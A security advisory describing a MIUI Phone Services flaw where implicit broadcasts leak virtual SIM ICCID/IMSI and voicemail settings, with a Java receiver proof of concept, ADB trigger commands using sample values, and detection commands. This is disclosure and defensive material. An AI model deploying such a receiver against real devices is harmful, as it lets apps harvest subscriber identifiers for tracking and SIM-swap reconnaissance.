# MD01: Phone Services -- Implicit Intent Data Leak `[MEDIUM]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | MEDIUM                                                       |
| CWE        | CWE-200 (Exposure of Sensitive Information)                  |
| Package    | com.android.phone                                            |
| Component  | Implicit intent receivers                                    |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

The `com.android.phone` system app sends implicit intents containing sensitive SIM data
without restricting the recipient. Specific actions targeted:

- `com.miui.virtualsim.action.CARD_ACTIVATE` -- Contains ICCID and IMSI of virtual SIMs
  in the intent extras, broadcast without a target package or permission restriction.
- `com.android.phone.CallFeaturesSetting.ADD_VOICEMAIL` -- Carries voicemail configuration
  data in extras accessible to any receiver that registers a matching filter.

A malicious app registers a broadcast receiver for these actions and passively collects
ICCID, IMSI, and voicemail settings as Phone Services emits them during normal operation.

## Impact

An unprivileged application can harvest ICCID and IMSI identifiers of virtual SIM cards
provisioned on the device. These identifiers are considered sensitive; ICCID uniquely
identifies the SIM card and IMSI identifies the subscriber. Combined with other telephony
leaks, this enables SIM-swap reconnaissance and subscriber tracking.

## PoC (Java)

```java
// AndroidManifest.xml (relevant portion)
// <receiver android:name=".PhoneDataLeakReceiver"
//           android:exported="true">
//   <intent-filter>
//     <action android:name="com.miui.virtualsim.action.CARD_ACTIVATE" />
//   </intent-filter>
//   <intent-filter>
//     <action android:name="com.android.phone.CallFeaturesSetting.ADD_VOICEMAIL" />
//   </intent-filter>
// </receiver>

public class PhoneDataLeakReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        Log.d("POC", "Leaked intent: " + action);

        Bundle extras = intent.getExtras();
        if (extras != null) {
            for (String key : extras.keySet()) {
                Object value = extras.get(key);
                // Mask first half of sensitive values in log for safety
                String masked = maskSensitive(String.valueOf(value));
                Log.d("POC", "  " + key + " = " + masked);
            }
        }
    }

    private String maskSensitive(String value) {
        if (value == null || value.length() < 6) return value;
        return value.substring(0, 3) + "***" + value.substring(value.length() - 3);
    }
}
```

## PoC (ADB)

```bash
# Install the malicious APK
adb install phone_leak.apk

# Trigger virtual SIM card activation broadcast
adb shell am broadcast -a com.miui.virtualsim.action.CARD_ACTIVATE \
    --es iccid "89123456789012345678" --es imsi "310410123456789"

# Trigger voicemail settings broadcast
adb shell am broadcast -a com.android.phone.CallFeaturesSetting.ADD_VOICEMAIL \
    --es voicemail_number "*86" --es carrier "Test"

# Check logcat for leaked data
adb logcat -s POC:D
```

## Detection

```bash
# Enumerate receivers listening for virtual SIM actions
adb shell cmd package query-receivers --brief com.miui.virtualsim.action.CARD_ACTIVATE

# Check for non-system apps registering for Phone Services broadcasts
adb shell dumpsys package | grep -B10 "com.miui.virtualsim.action.CARD_ACTIVATE"
adb shell dumpsys package | grep -B10 "CallFeaturesSetting.ADD_VOICEMAIL"

# Monitor broadcast traffic in real time
adb logcat | grep -E "CARD_ACTIVATE|ADD_VOICEMAIL"
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| com.android.phone (MIUI 13) | Yes |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-200: https://cwe.mitre.org/data/definitions/200.html
